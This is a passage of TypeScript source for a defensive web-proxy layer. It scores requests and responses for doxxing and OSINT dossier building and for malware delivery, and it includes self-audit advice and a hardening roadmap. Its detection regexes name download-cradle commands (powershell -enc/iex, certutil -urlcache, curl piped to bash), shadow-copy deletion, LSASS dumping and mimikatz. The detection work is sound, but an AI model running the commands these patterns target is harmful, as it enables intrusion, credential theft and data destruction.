// aliases, passkeys, breach alerts and broker opt-outs are the
// backstops, because OSINT mostly feeds on what is already public.
export type EagleOsintOptions = {
  mode?: "enforce" | "monitor"; blockScore?: number;
  allowPaths?: string[]; allowResponsePaths?: string[];
  maxDistinctSeedsPerHour?: number; maxIdentitiesPerResponse?: number;
};
export function inspectEagleOsintPayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = []; let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  hit(/\b(?:e4gl3os1nt|eagle[-\s]?osint|eagleosint)\b[^.\n]{0,120}\b(?:run|scan|search|lookup|track|trace|find|check|termux|python|install|clone|username|email|phone|target|victim|dossier|profile)\b/,
    95, "Eagle OSINT (E4GL3OS1NT-style) tool command");
  hit(/\b(?:e4gl3os1nt|eagle[-\s]?osint|eagleosint)\b/, 45,
    "Eagle OSINT tool terminology");
  hit(/\b(?:build|compile|generate|create|make|run)\b[^.\n]{0,60}\b(?:dossier|full\s+profile|identity\s+(?:report|profile)|background\s+(?:report|check))\b[^.\n]{0,80}\b(?:on|from|for|about)\b[^.\n]{0,50}\b(?:username|email|phone|person|target|victim|their|him|her|them)\b|\bdossier\b[^.\n]{0,60}\b(?:username|email|phone|target|victim|their)\b/,
    95, "one-seed identity dossier building");
  hit(/\b(?:aggregate|correlate|stitch|combine|collect|gather|scrape)\b[^.\n]{0,90}\b(?:social\s+(?:profiles?|accounts?|media)|breach(?:es)?|leaks?|dark\s*web|public\s+records?|people[-\s]?search)\b[^.\n]{0,70}\b(?:person|target|victim|their|username|email|phone)\b/,
    90, "multi-source identity aggregation about a person");
  hit(/\b(?:search|check|lookup|find|query|dump|buy|sell|trade)\b[^.\n]{0,70}\b(?:stealer\s+logs?|combo\s*lists?|breach\s+(?:database|dump|data)|leaked\s+(?:passwords?|credentials?|database)|dark\s*web\s+(?:leaks?|data|records?))\b[^.\n]{0,70}\b(?:their|victim|target|person|username|passwords?|credentials?)\b|\b(?:stealer\s+logs?|combo\s*lists?)\b[^.\n]{0,50}\b(?:for\s+sale|download|dump|fresh)\b/,
    95, "breach / stealer-log / combo-list lookup or trade");
  hit(/\b(?:find|get|lookup|trace|track|reveal)\b[^.\n]{0,60}\b(?:home\s+address|family|relatives|workplace|school|real\s+name|location|where\s+(?:he|she|they)\s+live\w*)\b[^.\n]{0,70}\b(?:from|of|for)\b[^.\n]{0,50}\b(?:username|email|phone|person|target|their|photo|ip)\b/,
    95, "people-search: address/family/workplace from one seed");
  hit(/\b(?:map|graph|list|find)\b[^.\n]{0,60}\b(?:friends|followers|family|connections|social\s+graph|contacts)\b[^.\n]{0,60}\b(?:of|for)\b[^.\n]{0,50}\b(?:target|victim|their|person|username|account)\b/,
    90, "social-graph mapping of a person");
  hit(/\b(?:reverse\s+image|face\s+(?:search|recognition|match\w*)|photo\s+search)\b[^.\n]{0,80}\b(?:identify|who\s+is|find\s+(?:their|the\s+person|identity|name|accounts?)|their\s+(?:name|identity|profiles?))\b/,
    90, "reverse-image / face-search identification");
  hit(/\b(?:check|test|scan)\b[^.\n]{0,60}\b(?:username|email|handle)\b[^.\n]{0,70}\b(?:exists?\s+(?:on|across)|across\s+(?:all\s+)?sites?|registered\s+on|which\s+sites?|every\s+(?:site|platform))\b|\bwhich\s+(?:sites?|platforms?|accounts?)\b[^.\n]{0,60}\b(?:email|username|phone)\b[^.\n]{0,40}\b(?:registered|exists?|used)\b/,
    90, "username/email existence sweep across sites");
  hit(/\btermux\b[^.\n]{0,80}\b(?:osint|eagle|dox\w*|people[-\s]?search|track\w*\s+(?:person|phone|username))\b[^.\n]{0,60}\b(?:install|run|clone|setup|tool|script)?\b/,
    85, "Termux OSINT kit aimed at a person");
  hit(/\b(?:dox{1,2}ing|dox\s+(?:drop|pack|bin)|publish\s+(?:their|his|her)\s+(?:address|phone|location|family))\b/,
    95, "doxxing pattern");
  // Checking your OWN exposure / privacy defence passes.
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|audit\s+(?:my|our|your\s+own)|my\s+own\s+(?:email|username|accounts?|privacy|exposure)|check\s+my\s+(?:own\s+)?(?:email|exposure)|breach\s+alerts?|data[-\s]?broker\s+opt[-\s]?outs?|private\s+profiles?|unique\s+usernames?|email\s+aliases)\b/.test(body) &&
      !/\b(?:victim|their\s+(?:address|family|accounts?|identity)|target\s+person|dox|stealer|combo\s*list|dossier\s+on)\b/.test(body))
    score = Math.min(score, 40);
  return { score: Math.min(score, 100), reasons };
}
export function auditEagleOsintDefence(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium", reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/personal\s+(?:email|phone|mobile|address)\s+(?:public|published|listed|on\s+(?:profile|website))|home\s+address\s+(?:public|published|listed)/,
    "critical", "personal email/phone/home address publicly listed (OSINT seed)",
    "Remove personal contact details; masked/relay number + email aliases only");
  exposed(/same\s+username\s+(?:everywhere|on\s+all|across)|one\s+username\s+(?:for\s+)?(?:everything|all\s+accounts?)/,
    "high", "same username everywhere (one seed links every account)",
    "Unique usernames per site; never reuse your main handle on sensitive accounts");
  exposed(/profiles?\s+(?:are\s+)?public|public\s+(?:social\s+)?profiles?|friends\s+list\s+public|followers\s+public/,
    "high", "public profiles / friends list (social-graph mapping is easy)",
    "Private profiles, friends list hidden, followers/following restricted");
  exposed(/no\s+(?:breach\s+alerts?|leak\s+alerts?)|breach\s+alerts?\s+(?:off|disabled)|passwords?\s+reused|reuse\s+(?:the\s+same\s+)?password/,
    "high", "no breach alerts / reused passwords (leak becomes takeover)",
    "Breach alerts on, unique password per account, passkeys/2FA, rotate on any leak");
  exposed(/photo\s+exif|exif\s+gps|gps\s+(?:in|on)\s+photos?|location\s+tags?\s+on|geotag\w*\s+(?:home|posts?)/,
    "high", "photo EXIF/GPS or location tags reveal home area",
    "Strip EXIF/GPS before posting, location tags off, no home/workplace geotags");
  exposed(/data[-\s]?broker\s+(?:listings?|profiles?)\s+(?:active|live|listed)|people[-\s]?search\s+(?:listing|profile)\s+(?:active|live)/,
    "medium", "data-broker / people-search listings active",
    "Opt out of data brokers + people-search sites; recheck quarterly, they re-list");
  exposed(/old\s+accounts?\s+(?:still\s+)?(?:open|active|forgotten)|forgotten\s+accounts?/,
    "medium", "old/forgotten accounts still open (extra dossier surface)",
    "Delete old accounts; each one is another profile, email and password to leak");
  exposed(/(?:family|workplace|school|employer)\s+(?:public|listed|on\s+profile|named)/,
    "medium", "family/workplace/school publicly named (people-search pivots)",
    "Keep family, employer and school off public profiles; separate work/personal identities");
  const missing = (present: RegExp, severity: "high" | "medium", reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/unique\s+usernames?/, "high", "no unique-username practice mentioned",
    "Different username per site so one seed cannot link your accounts");
  missing(/email\s+aliases|masked\s+email|relay\s+email/, "high",
    "no email aliases mentioned", "Per-site email aliases; personal email never published");
  missing(/private\s+profiles?/, "high", "no private profiles mentioned",
    "Private profiles + hidden friends list on every social account");
  missing(/passkeys?|two[-\s]?factor|2fa/, "high", "no passkeys/2FA mentioned",
    "Passkeys or 2FA everywhere, so a leaked password alone cannot take over");
  missing(/breach\s+alerts?/, "medium", "no breach alerts mentioned",
    "Breach/leak alerts on your emails + fast password rotation when one fires");
  missing(/data[-\s]?broker\s+opt[-\s]?outs?|opt[-\s]?out\s+of\s+(?:data\s+)?brokers?/, "medium",
    "no data-broker opt-outs mentioned", "Opt out of brokers/people-search; recheck quarterly");
  missing(/strip\s+(?:exif|metadata)|exif\s+(?:stripped|removed|off)/, "medium",
    "no photo EXIF stripping mentioned", "Strip EXIF/GPS from photos before posting");
  missing(/delete\s+old\s+accounts?|close\s+old\s+accounts?/, "medium",
    "no old-account cleanup mentioned", "Delete dormant accounts and their stored personal data");
  missing(/search\s+(?:my|your)\s+(?:own\s+)?(?:name|username|email)|self[-\s]?audit|own\s+exposure\s+(?:check|audit)/, "medium",
    "no self-audit mentioned", "Search your own name/username/email like an attacker would; fix what shows");
  const score = Math.min(100, findings.reduce((s, f) =>
    s + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
export class EagleOsintGuard {
  private options: EagleOsintOptions; private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0 };
  private seeds = new Map<string, Map<string, number>>();
  constructor(options: EagleOsintOptions = {},
    alert: Alert = (m) => console.warn("[eagle-osint]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) => path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any>; now?: number }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++;
      return { allow: true, score: 0, reasons: [] };
    }
    const ua = String(input.headers?.["user-agent"] ?? "");
    const text = [input.query ?? "", input.bodyText ?? "", ua].join("\n");
    const attack = inspectEagleOsintPayload(text);
    const reasons = [...attack.reasons]; let score = attack.score;
    if (/\b(?:e4gl3os1nt|eagle[-\s]?osint|eagleosint)\b/i.test(ua)) {
      score = Math.max(score, 90); reasons.push("Eagle OSINT tool user-agent");
    }
    // Distinct identity-seed probing cap (hashes only): fanning one
    // source across many usernames/emails/phones in an OSINT context
    // is dossier building, not browsing. Normal contact forms with
    // an email or two are nowhere near the cap and lack the context.
    const now = input.now ?? Date.now();
    if (/\b(?:osint|eagle|dossier|people[-\s]?search|lookup|trace|track|breach|leak|profile\s+search|username\s+(?:search|check))\b/i.test(text)) {
      const found = new Set<string>();
      for (const m of text.toLowerCase().matchAll(
          /[a-z0-9._%+-]+@[a-z0-9.-]+\.[a-z]{2,}|@[a-z0-9_]{3,30}\b|\+?\d[\d\s-]{7,}\d/g))
        found.add(createHash("sha256").update(m[0].replace(/[\s-]/g, ""))
          .digest("hex").slice(0, 16));
      if (found.size) {
        const source = input.ip ?? "?";
        const seen = this.seeds.get(source) ?? new Map<string, number>();
        for (const [id, ts] of seen) if (now - ts > 3_600_000) seen.delete(id);
        for (const id of found) seen.set(id, now);
        this.seeds.set(source, seen);
        if (seen.size > (this.options.maxDistinctSeedsPerHour ?? 20)) {
          score = Math.max(score, 90);
          reasons.push(`Eagle OSINT identity-seed probing cap (${seen.size}/hour)`);
        }
      }
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) {
      this.counts.allowed++; return { allow: true, score, reasons };
    }
    this.counts.denied++;
    this.alert(`EAGLE OSINT GUARD blocked ${path} from ${input.ip ?? "?"} (score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) return { block: false, reasons: [] };
    const reasons: string[] = []; const body = input.bodyText;
    if (/\b(?:dossier|identity\s+(?:report|profile)|people[-\s]?search\s+(?:results?|report)|osint\s+(?:report|results?|dossier))\b[^.\n]{0,120}\b(?:export|dump|all\s+records|full\s+(?:report|profile)|linked\s+accounts?)\b/i.test(body))
      reasons.push("identity dossier / OSINT report export in response");
    if (/\b(?:stealer\s+logs?|combo\s*lists?|breach\s+(?:dump|database|records?))\b[^.\n]{0,100}\b(?:export|dump|download|records?|passwords?)\b/i.test(body))
      reasons.push("breach/stealer-log records in response");
    const identities = (body.match(/[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}|\+?\d[\d\s-]{7,}\d/g) ?? []).length;
    if (identities > (this.options.maxIdentitiesPerResponse ?? 10) &&
        /\b(?:dossier|osint|profile|linked\s+accounts?|people[-\s]?search|breach|leak)\b/i.test(body))
      reasons.push(`bulk personal-identity bundle in response (${identities})`);
    const attack = inspectEagleOsintPayload(body);
    if (attack.score >= 90)
      reasons.push("Eagle OSINT pattern in response: " + attack.reasons.slice(0, 3).join("; "));
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(body).digest("hex").slice(0, 12);
    this.alert(`EAGLE OSINT GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}

// ===== Anti-Malware Guard (anti-malware program layer) =====
// The anti-malware *program* layer for your OWN site/app: like
// antivirus standing at the door, it quarantines (blocks) malware
// being delivered, hosted, uploaded or downloaded through your
// site — droppers/loaders, ransomware, stealers/keyloggers, RATs/
// backdoors, fake-antivirus/scareware alerts, malicious macros,
// drive-by downloads, fake software updates, AV/EDR disabling and
// evasion (crypters/packers/FUD), persistence planting and C2
// beacon setup — plus executable-file signatures (MZ/ELF headers)
// and download-cradle commands in request bodies, a per-source cap
// on distinct executable filenames probed per hour (hashes only),
// and malware-payload / ransom-note / fake-AV / C2-config exports
// in responses (hash-only logging). It never runs, installs,
// improves or distributes any malware and never scans anyone
// else's device. Removing malware, running your own antivirus
// scan and quarantining a suspicious file are defence and pass.
// Honest limit: pattern/signature defence-in-depth at the proxy —
// it is NOT a replacement for endpoint antivirus/EDR on devices,
// automatic updates, least-privilege accounts and immutable
// backups; a clean result here is not proof a file is safe.
// Military-grade *style* only — not a certification.
export type AntiMalwareOptions = {
  mode?: "enforce" | "monitor"; blockScore?: number;
  allowPaths?: string[]; allowResponsePaths?: string[];
  maxDistinctExecutablesPerHour?: number; maxPayloadsPerResponse?: number;
};
export function inspectAntiMalwarePayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = []; let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  hit(/\b(?:upload|host|distribute|deliver|spread|send|share|sell|deploy|install)\b[^.\n]{0,70}\b(?:malware|virus|trojan|ransomware|stealer|keylogger|rat|backdoor|rootkit|worm|spyware|dropper|loader|payload|infostealer|cryptominer)\b[^.\n]{0,60}\b(?:victim|target|users?|customers?|download|site|app|email|attachment|link)?\b/,
    95, "malware delivery/hosting/distribution");
  hit(/\b(?:disable|turn\s+off|kill|bypass|evade|blind|uninstall|remove)\b[^.\n]{0,60}\b(?:antivirus|anti[- ]?malware|windows\s+defender|defender|edr|endpoint\s+protection|real[- ]?time\s+protection)\b[^.\n]{0,60}\b(?:run|execute|install|payload|malware|undetected|silently|victim)?\b/,
    95, "antivirus/EDR disabling or evasion");
  hit(/\b(?:crypter|packer|obfuscat\w*|fud|fully\s+undetectable|undetectable)\b[^.\n]{0,70}\b(?:malware|virus|trojan|payload|rat|stealer|antivirus|defender|scan|detection)\b/,
    90, "crypter/packer/FUD anti-detection");
  hit(/\b(?:ransomware|encrypt\w*\s+(?:all\s+)?(?:files|documents|shares|backups)|ransom\s+note|pay\s+(?:the\s+)?ransom|decryptor\s+for\s+(?:payment|bitcoin|crypto)|delete\s+(?:shadow\s+copies|vss|backups)|vssadmin\s+delete)\b/,
    95, "ransomware behaviour / ransom demand");
  hit(/\b(?:stealer|keylogger|infostealer|credential\s+(?:stealer|theft|dumping)|browser\s+(?:password|cookie)\s+(?:stealer|theft)|lsass\s+dump|mimikatz)\b[^.\n]{0,60}\b(?:victim|target|logs?|panel|download|buy|sell|install|deploy)?\b/,
    90, "stealer/keylogger credential theft");
  hit(/\b(?:rat|remote\s+access\s+(?:trojan|tool)|backdoor|rootkit|botnet|command\s+and\s+control|c2)\b[^.\n]{0,70}\b(?:victim|target|beacon|server|panel|install|deploy|control|infect\w*)\b/,
    90, "RAT/backdoor/botnet/C2 control");
  hit(/\b(?:your\s+(?:computer|device|pc)\s+is\s+infected|virus\s+(?:detected|alert)|fake\s+(?:antivirus|virus\s+alert|security\s+alert)|scareware|call\s+(?:now|support|this\s+number)\b[^.\n]{0,50}\b(?:virus|infected|malware|remove))\b/,
    90, "fake-antivirus / scareware alert");
  hit(/\b(?:enable\s+(?:macros|content|editing)|macro\s+(?:malware|payload|virus)|malicious\s+(?:macro|document|attachment)|invoice\s+(?:docm|xlsm)\b[^.\n]{0,50}\b(?:macro|download|payload))\b/,
    85, "malicious macro document");
  hit(/\b(?:drive[- ]?by\s+download|silent\s+(?:install|download)|fake\s+(?:software\s+)?update|your\s+(?:flash|browser|software)\s+(?:is\s+out\s+of\s+date|needs\s+updating)\b[^.\n]{0,60}\b(?:download|install|update))\b/,
    90, "drive-by download / fake software update");
  hit(/\b(?:persistence|persist)\b[^.\n]{0,60}\b(?:registry\s+run|run\s+key|scheduled\s+task|startup\s+folder|service\s+install|wmi\s+subscription|crontab|systemd\s+unit)\b|\b(?:reg\s+add|reg\.exe\s+add)\b[^.\n]{0,80}\\run\b/,
    85, "malware persistence planting");
  hit(/\b(?:backdoor\w*|trojan\w*|poison\w*)\b[^.\n]{0,60}\b(?:package|dependency|library|update|release|installer|download)\b|\b(?:supply[- ]?chain\s+attack|typosquat\w*\s+package)\b/,
    90, "supply-chain / backdoored package");
  hit(/\b(?:powershell\b[^.\n]{0,60}\b(?:-enc|-encodedcommand|downloadstring|invoke-expression|iex\b)|certutil\b[^.\n]{0,50}-urlcache|bitsadmin\b[^.\n]{0,50}\/transfer|mshta\b[^.\n]{0,50}https?:|regsvr32\b[^.\n]{0,50}\/i:https?:|(?:curl|wget)\b[^.\n]{0,80}\|\s*(?:sh|bash)\b)/,
    95, "download-cradle command (dropper chain)");
  // Removing malware / scanning your OWN device / quarantine help passes.
  if (/\b(?:how\s+(?:do|to|can)|remove\s+(?:malware|a\s+virus)|antivirus\s+scan|scan\s+(?:my|our|your\s+own)|quarantine\s+(?:a\s+)?(?:suspicious|file)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop\s+malware|block\s+malware|my\s+own\s+(?:computer|device|pc))\b/.test(body) &&
      !/\b(?:victim|distribute|undetectable|crypter|ransom|stealer\s+logs?|fake\s+antivirus|your\s+(?:computer|device|pc)\s+is\s+infected|virus\s+alert|call\s+now|disable\s+(?:antivirus|defender|edr))\b/.test(body))
    score = Math.min(score, 40);
  return { score: Math.min(score, 100), reasons };
}
export function auditAntiMalwareDefence(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium", reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/(?:antivirus|anti[- ]?malware|defender|edr|real[- ]?time\s+protection)\s+(?:off|disabled|removed|uninstalled|expired)|no\s+(?:antivirus|anti[- ]?malware|edr|endpoint\s+protection)/,
    "critical", "antivirus/EDR off, expired or missing",
    "Real-time anti-malware + EDR on every device, tamper protection on, alerts monitored");
  exposed(/macros?\s+(?:enabled|allowed|on)\b|enable\s+(?:macros|content)\s+(?:for|on)\s+(?:all|every|documents?|attachments?)/,
    "critical", "Office macros enabled (top malware delivery route)",
    "Block macros from the internet by policy; signed macros only, never enable-content prompts");
  exposed(/(?:os|windows|macos|software|apps?)\s+(?:out\s+of\s+date|outdated|unpatched|end\s+of\s+life)|updates?\s+(?:off|disabled|manual|never)|patching\s+(?:off|disabled|none)/,
    "high", "outdated/unpatched OS or software (known holes stay open)",
    "Automatic updates on, patch criticals in days, retire end-of-life software");
  exposed(/admin(?:istrator)?\s+(?:account\s+)?(?:daily|every\s+day|for\s+everything|always)|daily\s+use\s+(?:as\s+)?admin|local\s+admin\s+for\s+(?:all|everyone|users?)/,
    "high", "daily work done as administrator (malware inherits full rights)",
    "Standard accounts daily; separate admin account, just-in-time elevation only");
  exposed(/no\s+backups?|backups?\s+(?:off\b|disabled|none|untested|never\s+tested|on\s+the\s+same\s+(?:disk|drive|server))/,
    "high", "no/untested/same-disk backups (ransomware wins)",
    "Immutable/offline backups, restore drills, backups unreachable from daily accounts");
  exposed(/download\w*\s+(?:software|apps?|files?)\s+from\s+(?:anywhere|any\s+site|unknown|random)|sideload\w*\s+(?:allowed|enabled|on)|unknown\s+sources\s+(?:allowed|enabled|on)/,
    "high", "software downloaded/sideloaded from anywhere",
    "Official stores/vendors only, download scanning + quarantine, app allowlisting where possible");
  exposed(/usb\s+(?:autorun|autoplay)\s+(?:on|enabled)|autorun\s+(?:on|enabled)|unknown\s+usb\s+(?:drives?\s+)?(?:used|plugged|allowed)/,
    "medium", "USB autorun on / unknown USB drives used",
    "Autorun/autoplay off, unknown USB treated as hostile, device control on work machines");
  exposed(/quarantine\s+(?:off|disabled|emptied\s+automatically|auto[- ]?deleted)|restore\s+(?:quarantined|from\s+quarantine)\s+(?:without|no)\s+(?:check|scan|review)/,
    "medium", "quarantine disabled or restored without review",
    "Quarantine on, review before restore, hash-check suspicious files, never just re-run them");
  const missing = (present: RegExp, severity: "high" | "medium", reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/real[- ]?time\s+(?:protection|anti[- ]?malware|antivirus)|antivirus\s+(?:on|enabled|active)/, "high",
    "no real-time anti-malware mentioned", "Real-time anti-malware on every device, tamper protection on");
  missing(/\bedr\b|endpoint\s+(?:detection|protection)/, "high",
    "no EDR mentioned", "EDR with behaviour detection + monitored alerts, not signatures alone");
  missing(/automatic\s+updates?|auto[- ]?updates?\s+(?:on|enabled)/, "high",
    "no automatic updates mentioned", "Automatic OS/app updates on; patch criticals in days");
  missing(/immutable\s+backups?|offline\s+backups?|restore\s+drills?/, "high",
    "no immutable/offline backups mentioned", "Immutable/offline backups + restore drills (ransomware recovery)");
  missing(/least[- ]?privilege|standard\s+accounts?|separate\s+admin/, "medium",
    "no least-privilege accounts mentioned", "Standard daily accounts; separate admin, just-in-time elevation");
  missing(/block\s+macros?|macros?\s+(?:blocked|disabled\s+from\s+the\s+internet)/, "medium",
    "no macro blocking mentioned", "Block internet macros by policy; signed macros only");
  missing(/download\s+(?:scanning|scan)|quarantine\s+(?:on|enabled)|scan\s+(?:downloads?|attachments?|uploads?)/, "medium",
    "no download/attachment scanning + quarantine mentioned",
    "Scan downloads, attachments and uploads; quarantine suspicious files before use");
  missing(/app\s+allowlisting|application\s+allowlisting|allowlist\w*\s+(?:apps?|software)/, "medium",
    "no app allowlisting mentioned", "App allowlisting on servers/kiosks; official stores only elsewhere");
  missing(/phishing\s+(?:training|awareness)|security\s+(?:training|awareness)/, "medium",
    "no phishing/security training mentioned", "Regular phishing training — people are the first anti-malware layer");
  const score = Math.min(100, findings.reduce((s, f) =>
    s + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
export class AntiMalwareGuard {
  private options: AntiMalwareOptions; private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0, quarantined: 0 };
  private executables = new Map<string, Map<string, number>>();
  constructor(options: AntiMalwareOptions = {},
    alert: Alert = (m) => console.warn("[anti-malware]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) => path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any>; now?: number }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++;
      return { allow: true, score: 0, reasons: [] };
    }
    const ua = String(input.headers?.["user-agent"] ?? "");
    const text = [input.query ?? "", input.bodyText ?? "", ua].join("\n");
    const attack = inspectAntiMalwarePayload(text);
    const reasons = [...attack.reasons]; let score = attack.score;
    // Quarantine: actual executable signatures / download cradles in
    // the body are stopped at the door, whatever the surrounding text.
    const raw = input.bodyText ?? "";
    if ((raw.includes("MZ") && /this program cannot be run in dos mode/i.test(raw)) ||
        raw.includes("\u007fELF") || /\xfe\xed\xfa[\xce\xcf]/.test(raw)) {
      score = Math.max(score, 95); reasons.push("executable file signature quarantined (MZ/ELF/Mach-O)");
      this.counts.quarantined++;
    }
    // Distinct executable filenames probed/uploaded per source/hour
    // (hashes only) — fanning many .exe/.dll/.ps1 names through an
    // upload/download context is malware staging, not browsing.
    const now = input.now ?? Date.now();
    if (/\b(?:upload|download|install|payload|malware|exe|executable|attachment)\b/i.test(text)) {
      const found = new Set<string>();
      for (const m of text.toLowerCase().matchAll(
          /[a-z0-9._-]+\.(?:exe|dll|scr|bat|cmd|ps1|vbs|hta|jar|msi|com)\b/g))
        found.add(createHash("sha256").update(m[0]).digest("hex").slice(0, 16));
      if (found.size) {
        const source = input.ip ?? "?";
        const seen = this.executables.get(source) ?? new Map<string, number>();
        for (const [id, ts] of seen) if (now - ts > 3_600_000) seen.delete(id);
        for (const id of found) seen.set(id, now);
        this.executables.set(source, seen);
        if (seen.size > (this.options.maxDistinctExecutablesPerHour ?? 20)) {
          score = Math.max(score, 90);
          reasons.push(`anti-malware executable staging cap (${seen.size}/hour)`);
        }
      }
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) {
      this.counts.allowed++; return { allow: true, score, reasons };
    }
    this.counts.denied++;
    this.alert(`ANTI-MALWARE GUARD blocked ${path} from ${input.ip ?? "?"} (score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) return { block: false, reasons: [] };
    const reasons: string[] = []; const body = input.bodyText;
    if (/\b(?:your\s+(?:files|documents)\s+(?:have\s+been\s+)?encrypted|ransom\s+note|pay\s+(?:the\s+)?ransom|decryptor\s+for\s+(?:payment|bitcoin|crypto))\b/i.test(body))
      reasons.push("ransom note / ransomware demand in response");
    if (/\b(?:your\s+(?:computer|device|pc)\s+is\s+infected|virus\s+(?:detected|alert)|fake\s+(?:antivirus|security\s+alert)|call\s+(?:now|support|this\s+number)\b[^.\n]{0,50}\b(?:virus|infected|malware))\b/i.test(body))
      reasons.push("fake-antivirus / scareware alert in response");
    if (/\b(?:c2|command\s+and\s+control|stealer\s+panel|botnet\s+panel)\b[^.\n]{0,100}\b(?:export|config|panel|records?|victims?|logs?)\b/i.test(body))
      reasons.push("C2/stealer/botnet panel or config in response");
    const payloads = (body.match(/[A-Za-z0-9._-]+\.(?:exe|dll|scr|bat|cmd|ps1|vbs|hta|jar|msi|com)\b/g) ?? []).length;
    if (payloads > (this.options.maxPayloadsPerResponse ?? 20) &&
        /\b(?:malware|payload|dropper|loader|trojan|stealer|ransomware|download)\b/i.test(body))
      reasons.push(`bulk malware payload bundle in response (${payloads})`);
    const attack = inspectAntiMalwarePayload(body);
    if (attack.score >= 90)
      reasons.push("anti-malware pattern in response: " + attack.reasons.slice(0, 3).join("; "));
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++; this.counts.quarantined++;
    const hash = createHash("sha256").update(body).digest("hex").slice(0, 12);
    this.alert(`ANTI-MALWARE GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}


export const HARDENING_ROADMAP = [
  "CDN/host volumetric DDoS absorption in front of this proxy (no single server absorbs a flood).",
  "Passkeys/WebAuthn + mTLS client certificates for admin (stronger than TOTP + VPN address).",
  "Immutable/offline backups + restore drills (ransomware defence is recovery, not just blocking).",
  "Ship the signed audit log to remote WORM/object-lock storage + signed alert webhooks.",
  "Dependency pinning, SBOM and signed releases for the app behind the proxy (supply chain).",
  "Certificate expiry + Certificate Transparency monitoring; DNS CAA/DNSSEC; email SPF/DKIM/DMARC.",
  "Antivirus scan + image re-encode/metadata strip in the app for uploads; serve uploads from a separate domain.",
  "Egress allowlist on the app server so a compromised app cannot call out anywhere (SSRF defence in depth).",
  "Shared state (e.g. Redis) before running more than one proxy instance, so bans/scores agree.",
  "Run a secret scanner (e.g. TruffleHog/gitleaks) in CI + pre-commit on your own repos, rotate any secret ever committed, and enable GitHub secret scanning/push protection.",
  "Active Directory tiering: audit your own privilege paths to Tier 0, remove standing Domain Admins, LAPS + Protected Users + gMSA, LDAP/SMB signing, just-in-time elevation.",
  "Egress firewall on the app server: deny outbound connections except named services, so a reverse shell has nowhere to connect.",
